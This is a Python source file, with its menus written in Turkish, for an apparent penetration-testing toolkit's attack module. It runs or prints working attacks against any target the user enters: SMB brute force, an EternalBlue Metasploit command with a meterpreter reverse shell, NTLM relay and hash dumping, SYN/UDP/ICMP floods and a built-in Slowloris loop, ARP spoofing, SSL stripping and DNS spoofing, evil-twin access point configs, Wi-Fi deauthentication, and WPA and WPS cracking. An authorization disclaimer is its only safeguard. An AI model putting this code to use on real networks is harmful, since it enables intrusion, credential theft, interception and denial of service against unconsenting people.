import shutil
import os
from core.ui import section, hdr, ok, err, info, warn, ask, C
from core.executor import run_tool
from core.logger import add_finding

# ─── UYARI ────────────────────────────────────────────────────────
DISCLAIMER = f"""
  {C.RED}{C.BOLD}╔══════════════════════════════════════════════════════════════╗
  ║  UYARI: Bu modüldeki araçlar yalnızca YETKİLİ sızma testi   ║
  ║  ortamlarında kullanılabilir. Yetkisiz kullanım yasaldışıdır.║
  ╚══════════════════════════════════════════════════════════════╝{C.RESET}
"""

def show_disclaimer():
    print(DISCLAIMER)
    ch = ask("Devam etmek istiyor musunuz? (e/H) ")
    return ch.lower() == "e"


# ─── SMB SALDIRI MODÜLü ───────────────────────────────────────────
def smb_menu():
    section("🪟 SMB SALDIRILARI & ENUMERATION")
    if not show_disclaimer():
        return

    opts = {
        "1": "SMB Enum (Nmap scripts)",
        "2": "SMB Share & User Listele (enum4linux)",
        "3": "SMB Brute Force (Hydra)",
        "4": "MS17-010 EternalBlue Tespiti (Nmap)",
        "5": "MS17-010 EternalBlue Exploit (Metasploit komutu)",
        "6": "SMB Relay Saldırısı (Responder + Impacket komut kılavuzu)",
        "7": "Null Session Testi",
        "8": "SMBMap ile Share İzinlerini Listele",
        "9": "CrackMapExec SMB Tarama",
        "0": "Geri"
    }
    for k, v in opts.items():
        print(f"  {C.YELLOW}[{k}]{C.RESET} {v}")
    ch = ask("Seçim: ")
    if ch == "0":
        return

    target = ask("Hedef IP/Range (örn: 192.168.1.1 veya 192.168.1.0/24): ")
    if not target:
        return

    if ch == "1":
        # Nmap SMB scriptleri
        hdr("Nmap SMB Enumeration")
        if shutil.which("nmap"):
            run_tool(["nmap", "-p", "445,139", "--script",
                      "smb-enum-shares,smb-enum-users,smb-os-discovery,smb-security-mode",
                      "-T4", target], timeout=300)
        else:
            err("nmap bulunamadı.")

    elif ch == "2":
        # enum4linux
        hdr("enum4linux SMB Enumeration")
        if shutil.which("enum4linux"):
            run_tool(["enum4linux", "-a", target], timeout=300)
        else:
            warn("enum4linux bulunamadı.")
            info("WSL: sudo apt install enum4linux")
            # Manuel alternatif
            hdr("Alternatif: smbclient ile manual tarama")
            info(f"smbclient -L //{target} -N")
            info(f"smbclient //{target}/share -N")

    elif ch == "3":
        # Hydra SMB brute
        hdr("Hydra SMB Brute Force")
        user = ask("Kullanıcı adı (veya wordlist dosyası için '-L /path'): ")
        wl = ask("Parola wordlist: ")
        if shutil.which("hydra"):
            run_tool(["hydra", "-l", user, "-P", wl, "smb://"+target], timeout=600)
        else:
            err("hydra bulunamadı.")
            info(f"Komut: hydra -l {user} -P {wl} smb://{target}")

    elif ch == "4":
        # EternalBlue tespiti
        hdr("MS17-010 EternalBlue Tespiti")
        if shutil.which("nmap"):
            run_tool(["nmap", "-p", "445", "--script", "smb-vuln-ms17-010",
                      "-T4", target], timeout=180)
        else:
            err("nmap bulunamadı.")

    elif ch == "5":
        # EternalBlue Metasploit
        hdr("MS17-010 EternalBlue (Metasploit)")
        lhost = ask("LHOST (kendi IP): ")
        lport = ask("LPORT [4444]: ") or "4444"
        msf_cmd = (
            f"msfconsole -q -x '"
            f"use exploit/windows/smb/ms17_010_eternalblue; "
            f"set RHOSTS {target}; "
            f"set LHOST {lhost}; "
            f"set LPORT {lport}; "
            f"set PAYLOAD windows/x64/meterpreter/reverse_tcp; "
            f"run'"
        )
        hdr("Çalıştırılacak Metasploit Komutu")
        print(f"\n  {C.GREEN}{msf_cmd}{C.RESET}\n")
        ok("Komutu kopyalayıp terminale yapıştırın.")
        add_finding(f"EternalBlue hedef: {target}")

    elif ch == "6":
        # SMB Relay
        hdr("SMB Relay Saldırısı (NTLM Hash Yakalama)")
        print(f"\n  {C.YELLOW}ADIM 1: Responder ile Hash Yakalama{C.RESET}")
        iface = ask("Ağ arayüzü (örn: eth0, wlan0): ") or "eth0"
        info(f"Responder komutu: responder -I {iface} -rdwv")
        print(f"\n  {C.YELLOW}ADIM 2: Impacket SMB Relay{C.RESET}")
        info(f"ntlmrelayx.py -t smb://{target} -smb2support")
        print(f"\n  {C.YELLOW}ADIM 3: Secrets Dump (Hash elde edildikten sonra){C.RESET}")
        info(f"secretsdump.py -just-dc domain/user@{target}")

    elif ch == "7":
        # Null Session
        hdr("Null Session Testi")
        info(f"smbclient -L //{target} -N")
        info(f"rpcclient -U '' {target} -N")
        if shutil.which("smbclient"):
            run_tool(["smbclient", "-L", f"//{target}", "-N"], timeout=30)

    elif ch == "8":
        # SMBMap
        hdr("SMBMap")
        if shutil.which("smbmap"):
            run_tool(["smbmap", "-H", target], timeout=120)
        else:
            warn("smbmap bulunamadı.")
            info("pip install smbmap  veya  sudo apt install smbmap")

    elif ch == "9":
        # CrackMapExec
        hdr("CrackMapExec SMB")
        user = ask("Kullanıcı (boş=guest): ") or "guest"
        pwd = ask("Parola (boş=boş): ") or ""
        if shutil.which("crackmapexec") or shutil.which("cme"):
            cme = "crackmapexec" if shutil.which("crackmapexec") else "cme"
            run_tool([cme, "smb", target, "-u", user, "-p", pwd,
                      "--shares", "--users"], timeout=300)
        else:
            warn("crackmapexec bulunamadı.")
            info("pip install crackmapexec")


# ─── DoS / Stres Testi ────────────────────────────────────────────
def dos_menu():
    section("💀 DoS / STRES TESTİ [Yalnızca YETKİLİ Sistemlerde]")
    if not show_disclaimer():
        return

    opts = {
        "1": "hping3 — SYN Flood (TCP)",
        "2": "hping3 — UDP Flood",
        "3": "hping3 — ICMP Flood (Ping Flood)",
        "4": "hping3 — Slowloris (HTTP bağlantı doldurma)",
        "5": "Slowloris (Python tabanlı)",
        "6": "HTTP Stres Testi (ab - Apache Bench)",
        "0": "Geri"
    }
    for k, v in opts.items():
        print(f"  {C.YELLOW}[{k}]{C.RESET} {v}")
    ch = ask("Seçim: ")
    if ch == "0":
        return

    target = ask("Hedef IP: ")
    if not target:
        return

    if ch == "1":
        port = ask("Hedef Port [80]: ") or "80"
        count = ask("Paket sayısı [1000]: ") or "1000"
        hdr("SYN Flood (hping3)")
        cmd = f"hping3 --syn -p {port} -c {count} --fast {target}"
        info(f"Komut: {cmd}")
        if shutil.which("hping3"):
            run_tool(["hping3", "--syn", "-p", port, "-c", count, "--fast", target], timeout=120)
        else:
            warn("hping3 bulunamadı. WSL: sudo apt install hping3")

    elif ch == "2":
        port = ask("Hedef Port [53]: ") or "53"
        hdr("UDP Flood (hping3)")
        cmd = f"hping3 --udp -p {port} --fast {target}"
        info(f"Komut: {cmd}")
        if shutil.which("hping3"):
            run_tool(["hping3", "--udp", "-p", port, "--fast", target], timeout=60)
        else:
            warn("hping3 bulunamadı.")

    elif ch == "3":
        hdr("ICMP Flood (hping3)")
        if shutil.which("hping3"):
            run_tool(["hping3", "--icmp", "--fast", target], timeout=60)
        else:
            warn("hping3 bulunamadı.")

    elif ch == "4":
        port = ask("Hedef Port [80]: ") or "80"
        hdr("Slowloris — hping3 TCP bağlantı doldurma")
        info(f"hping3 -S --flood -V -p {port} {target}")
        if shutil.which("hping3"):
            run_tool(["hping3", "-S", "--flood", "-p", port, target], timeout=60)

    elif ch == "5":
        # Slowloris Python
        hdr("Slowloris (Python)")
        port = int(ask("Hedef Port [80]: ") or "80")
        conn_count = int(ask("Bağlantı sayısı [200]: ") or "200")
        info(f"{target}:{port} hedefine {conn_count} yavaş bağlantı açılıyor...")
        import socket, time, random
        try:
            sockets = []
            for _ in range(conn_count):
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(4)
                try:
                    s.connect((target, port))
                    s.send(f"GET /?{random.randint(0,2000)} HTTP/1.1\r\n".encode())
                    s.send(f"Host: {target}\r\nUser-Agent: Mozilla/5.0\r\n".encode())
                    sockets.append(s)
                except:
                    pass
            ok(f"{len(sockets)} bağlantı açık tutuldu.")
            warn("Ctrl+C ile durdurun.")
            while True:
                for s in list(sockets):
                    try:
                        s.send(f"X-a: {random.randint(1,5000)}\r\n".encode())
                    except:
                        sockets.remove(s)
                time.sleep(15)
        except KeyboardInterrupt:
            ok("Slowloris durduruldu.")
            for s in sockets:
                try: s.close()
                except: pass

    elif ch == "6":
        url = ask("Hedef URL: ")
        req_count = ask("İstek sayısı [1000]: ") or "1000"
        concurrent = ask("Eş zamanlı [50]: ") or "50"
        hdr("Apache Bench HTTP Stres")
        if shutil.which("ab"):
            run_tool(["ab", "-n", req_count, "-c", concurrent, url], timeout=120)
        else:
            warn("apache2-utils (ab) bulunamadı.")
            info(f"Komut: ab -n {req_count} -c {concurrent} {url}")


# ─── MAN-IN-THE-MIDDLE ────────────────────────────────────────────
def mitm_menu():
    section("🕵️ MAN-IN-THE-MIDDLE (MitM) SALDIRILARI")
    if not show_disclaimer():
        return

    opts = {
        "1": "ARP Spoofing (arpspoof)",
        "2": "Bettercap — ARP + HTTP/HTTPS MitM",
        "3": "Ettercap — GUI/TUI başlat",
        "4": "Responder — LLMNR/NBT-NS Poisoning",
        "5": "MitM Proxy (mitmproxy)",
        "6": "SSL Stripping (sslstrip)",
        "7": "DNS Spoof (dnschef)",
        "0": "Geri"
    }
    for k, v in opts.items():
        print(f"  {C.YELLOW}[{k}]{C.RESET} {v}")
    ch = ask("Seçim: ")
    if ch == "0":
        return

    if ch == "1":
        # ARP Spoofing
        hdr("ARP Spoofing (arpspoof)")
        iface = ask("Arayüz (örn: eth0): ") or "eth0"
        gateway = ask("Gateway IP: ")
        victim = ask("Kurban IP: ")
        print(f"\n  {C.YELLOW}Terminal 1 — Gateway'i zehirle:{C.RESET}")
        info(f"arpspoof -i {iface} -t {victim} {gateway}")
        print(f"\n  {C.YELLOW}Terminal 2 — Kurbanı zehirle:{C.RESET}")
        info(f"arpspoof -i {iface} -t {gateway} {victim}")
        print(f"\n  {C.YELLOW}IP Forwarding aktifleştir:{C.RESET}")
        info("echo 1 > /proc/sys/net/ipv4/ip_forward")

    elif ch == "2":
        # Bettercap
        hdr("Bettercap MitM")
        iface = ask("Arayüz: ") or "eth0"
        if shutil.which("bettercap"):
            hdr("Bettercap Komutları")
            info(f"bettercap -iface {iface}")
            print(f"\n  {C.CYAN}Bettercap içinde:{C.RESET}")
            info("net.probe on")
            info("net.show")
            info("set arp.spoof.fullduplex true")
            info("set arp.spoof.targets 192.168.1.0/24")
            info("arp.spoof on")
            info("net.sniff on")
            info("set https.proxy.sslstrip true")
            info("https.proxy on")
            ask("Bettercap çalıştırılsın mı? (e/H) ")
            run_tool(["bettercap", "-iface", iface], timeout=0)
        else:
            warn("bettercap bulunamadı.")
            info("sudo apt install bettercap  veya  go install github.com/bettercap/bettercap@latest")

    elif ch == "3":
        # Ettercap
        hdr("Ettercap")
        iface = ask("Arayüz: ") or "eth0"
        if shutil.which("ettercap"):
            run_tool(["ettercap", "-T", "-i", iface, "-M", "arp:remote", "///", "///"], timeout=0)
        else:
            warn("ettercap bulunamadı.")
            info("sudo apt install ettercap-text-only")

    elif ch == "4":
        # Responder
        hdr("Responder — LLMNR/NBT-NS Poisoning")
        iface = ask("Arayüz: ") or "eth0"
        if shutil.which("responder"):
            run_tool(["responder", "-I", iface, "-rdwv"], timeout=0)
        else:
            warn("Responder bulunamadı.")
            info("sudo apt install responder")
            info("git clone https://github.com/lgandx/Responder")

    elif ch == "5":
        # mitmproxy
        hdr("mitmproxy")
        port = ask("Proxy port [8080]: ") or "8080"
        if shutil.which("mitmproxy"):
            run_tool(["mitmproxy", "-p", port], timeout=0)
        else:
            warn("mitmproxy bulunamadı.")
            info("pip install mitmproxy")

    elif ch == "6":
        # sslstrip
        hdr("SSL Stripping (sslstrip)")
        port = ask("sslstrip port [10000]: ") or "10000"
        if shutil.which("sslstrip"):
            info("Önce iptables kuralı ekleyin:")
            info("iptables -t nat -A PREROUTING -p tcp --destination-port 80 -j REDIRECT --to-port 10000")
            run_tool(["sslstrip", "-l", port], timeout=0)
        else:
            warn("sslstrip bulunamadı.")
            info("pip install sslstrip")

    elif ch == "7":
        # DNS Spoof
        hdr("DNS Spoofing (dnschef)")
        domain = ask("Hedef Domain (örn: example.com): ")
        fake_ip = ask("Sahte IP (kendi IP): ")
        if shutil.which("dnschef"):
            run_tool(["dnschef", f"--fakeip={fake_ip}", f"--fakedomains={domain}",
                      "--interface=0.0.0.0"], timeout=0)
        else:
            info(f"Komut: dnschef --fakeip={fake_ip} --fakedomains={domain}")
            warn("dnschef bulunamadı. pip install dnschef")


# ─── EVIL TWIN / WiFi SALDIRILARI ────────────────────────────────
def evil_twin_menu():
    section("📡 EVIL TWIN & WiFi SALDIRILARI")
    if not show_disclaimer():
        return

    opts = {
        "1": "Evil Twin AP Kurulumu (hostapd + dnsmasq)",
        "2": "Deauthentication Saldırısı (aireplay-ng)",
        "3": "WPA/WPA2 Handshake Yakalama (airodump-ng)",
        "4": "WPA Handshake Kırma (aircrack-ng / hashcat)",
        "5": "WPS PIN Bruteforce (reaver)",
        "6": "WiFi Monitor Mode Aç/Kapat",
        "7": "Ağları Listele (airodump-ng)",
        "0": "Geri"
    }
    for k, v in opts.items():
        print(f"  {C.YELLOW}[{k}]{C.RESET} {v}")
    ch = ask("Seçim: ")
    if ch == "0":
        return

    if ch == "1":
        # Evil Twin AP
        hdr("Evil Twin Erişim Noktası")
        iface = ask("WiFi arayüzü (monitor modunda olmalı, örn: wlan0mon): ") or "wlan0mon"
        ssid = ask("Klonlanacak SSID (hedef ağ adı): ")
        channel = ask("Kanal (örn: 6): ") or "6"
        lhost = ask("Kendi IP (captive portal için): ") or "192.168.1.1"

        # hostapd.conf üret
        hostapd_conf = f"""interface={iface}
driver=nl80211
ssid={ssid}
hw_mode=g
channel={channel}
macaddr_acl=0
ignore_broadcast_ssid=0
"""
        # dnsmasq.conf üret
        dnsmasq_conf = f"""interface={iface}
dhcp-range=192.168.1.2,192.168.1.100,12h
dhcp-option=3,{lhost}
dhcp-option=6,{lhost}
server=8.8.8.8
log-queries
log-dhcp
listen-address=127.0.0.1
address=/#/{lhost}
"""
        # Dosyaları yaz
        with open("/tmp/hostapd_evil.conf", "w") as f:
            f.write(hostapd_conf)
        with open("/tmp/dnsmasq_evil.conf", "w") as f:
            f.write(dnsmasq_conf)

        ok("hostapd.conf ve dnsmasq.conf dosyaları oluşturuldu.")
        hdr("Çalıştırma Sırası")
        info(f"1) ifconfig {iface} up {lhost} netmask 255.255.255.0")
        info("2) hostapd /tmp/hostapd_evil.conf &")
        info("3) dnsmasq -C /tmp/dnsmasq_evil.conf -d")
        info("4) iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE")
        info(f"5) Captive portal için: python3 -m http.server 80 (dizinde index.html olacak)")

    elif ch == "2":
        # Deauth
        hdr("Deauthentication Saldırısı (aireplay-ng)")
        iface = ask("Monitor arayüzü (örn: wlan0mon): ") or "wlan0mon"
        bssid = ask("Hedef AP BSSID (MAC): ")
        client = ask("Hedef Client MAC (boş=tüm clientlar): ") or "FF:FF:FF:FF:FF:FF"
        count = ask("Paket sayısı [0=sonsuz]: ") or "0"
        if shutil.which("aireplay-ng"):
            cmd = ["aireplay-ng", "--deauth", count, "-a", bssid, "-c", client, iface]
            run_tool(cmd, timeout=0)
        else:
            info(f"Komut: aireplay-ng --deauth {count} -a {bssid} -c {client} {iface}")
            warn("aireplay-ng bulunamadı. sudo apt install aircrack-ng")

    elif ch == "3":
        # WPA Handshake
        hdr("WPA Handshake Yakalama (airodump-ng)")
        iface = ask("Monitor arayüzü: ") or "wlan0mon"
        bssid = ask("Hedef BSSID: ")
        channel = ask("Kanal: ") or "6"
        out = ask("Çıktı dosyası [handshake]: ") or "handshake"
        if shutil.which("airodump-ng"):
            run_tool(["airodump-ng", "-c", channel, "--bssid", bssid,
                      "-w", out, iface], timeout=0)
        else:
            info(f"Komut: airodump-ng -c {channel} --bssid {bssid} -w {out} {iface}")
            warn("airodump-ng bulunamadı. sudo apt install aircrack-ng")

    elif ch == "4":
        # WPA Kırma
        hdr("WPA Handshake Kırma")
        cap_file = ask("Handshake dosyası (.cap): ")
        wl = ask("Wordlist: ")
        print(f"\n  {C.YELLOW}aircrack-ng:{C.RESET}")
        info(f"aircrack-ng {cap_file} -w {wl}")
        print(f"\n  {C.YELLOW}Hashcat (hcxtools ile dönüştür):{C.RESET}")
        info(f"hcxpcapngtool -o hash.hc22000 {cap_file}")
        info(f"hashcat -m 22000 hash.hc22000 {wl} --force")
        if shutil.which("aircrack-ng") and cap_file:
            aircrack = ask("aircrack-ng ile başlat? (e/H) ")
            if aircrack.lower() == "e":
                run_tool(["aircrack-ng", cap_file, "-w", wl], timeout=3600)

    elif ch == "5":
        # WPS Reaver
        hdr("WPS PIN Bruteforce (reaver)")
        iface = ask("Monitor arayüzü: ") or "wlan0mon"
        bssid = ask("Hedef BSSID: ")
        if shutil.which("reaver"):
            run_tool(["reaver", "-i", iface, "-b", bssid, "-vv"], timeout=0)
        else:
            info(f"Komut: reaver -i {iface} -b {bssid} -vv")
            warn("reaver bulunamadı. sudo apt install reaver")

    elif ch == "6":
        # Monitor Mode
        hdr("Monitor Mode Yönetimi")
        iface = ask("Arayüz (örn: wlan0): ") or "wlan0"
        action = ask("Aç (1) / Kapat (2): ")
        if action == "1":
            info("Monitor mode açılıyor...")
            if shutil.which("airmon-ng"):
                run_tool(["airmon-ng", "start", iface], timeout=10)
            else:
                info(f"iwconfig {iface} mode monitor")
                info(f"ip link set {iface} up")
        else:
            if shutil.which("airmon-ng"):
                run_tool(["airmon-ng", "stop", iface+"mon"], timeout=10)
            else:
                info(f"iwconfig {iface} mode managed")

    elif ch == "7":
        # Ağları listele
        hdr("Yakındaki WiFi Ağları (airodump-ng)")
        iface = ask("Monitor arayüzü: ") or "wlan0mon"
        if shutil.which("airodump-ng"):
            run_tool(["airodump-ng", iface], timeout=30)
        else:
            warn("airodump-ng bulunamadı.")


# ─── ANA MENÜ ─────────────────────────────────────────────────────
def run_attacks_module():
    while True:
        section("⚔️ SALDIRI MODÜLLERİ")
        opts = {
            "1": "🪟 SMB Saldırıları (EternalBlue, Relay, Enum)",
            "2": "💀 DoS / Stres Testi (hping3, Slowloris, AB)",
            "3": "🕵️ Man-in-the-Middle (ARP, Bettercap, Responder, DNS Spoof)",
            "4": "📡 Evil Twin & WiFi Saldırıları (Deauth, WPA Crack, Reaver)",
            "0": "Ana Menüye Dön"
        }
        for k, v in opts.items():
            color = C.RED if k != "0" else C.DIM
            print(f"  {color}[{k}]{C.RESET} {v}")

        ch = ask("Seçim: ")
        if ch == "0":
            break
        elif ch == "1":
            smb_menu()
        elif ch == "2":
            dos_menu()
        elif ch == "3":
            mitm_menu()
        elif ch == "4":
            evil_twin_menu()
